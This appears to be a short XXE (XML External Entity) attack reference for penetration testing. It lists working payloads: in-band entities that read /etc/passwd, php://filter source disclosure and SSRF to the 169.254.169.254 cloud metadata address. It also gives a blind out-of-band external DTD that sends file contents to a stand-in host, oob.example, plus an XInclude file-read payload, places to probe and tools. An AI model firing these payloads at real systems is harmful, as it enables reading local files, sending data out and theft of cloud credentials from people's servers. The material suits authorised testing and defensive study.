# xxe — Reference: payloads, parsers, OOB setup

Load on demand. CWE-611, PortSwigger XXE topic.

## In-band payload

```xml
<?xml version="1.0"?>
<!DOCTYPE r [ <!ENTITY xxe SYSTEM "file:///etc/passwd"> ]>
<r>&xxe;</r>
```
Variants: `php://filter/convert.base64-encode/resource=index.php` (source read), `http://169.254.169.254/...` (SSRF/metadata).

## Blind OOB (external DTD on your server)

```xml
<!DOCTYPE r [ <!ENTITY % dtd SYSTEM "http://oob.example/evil.dtd"> %dtd; ]>
<r>&send;</r>
```
evil.dtd: `<!ENTITY % file SYSTEM "file:///etc/passwd"> <!ENTITY % send SYSTEM "http://oob.example/?d=%file;"> %send;` — needs an HTTP server that logs params (collaborator/interactsh/webhook.site).

## Sinks to check

SVG/XML/DOCX/XLSX uploads, SOAP, SAML SP metadata + ACS, RSS/Atom import, sitemap fetch, `Content-Type: application/xml` endpoints, XInclude (`<xi:include href="file:///etc/passwd" parse="text"/>`).

## Tools

curl/Burp, interactsh/collaborator, xmllint (local validation), PayloadsAllTheThings XXE.

## Best-in-field reading

See `../RESOURCES.md` (injection).
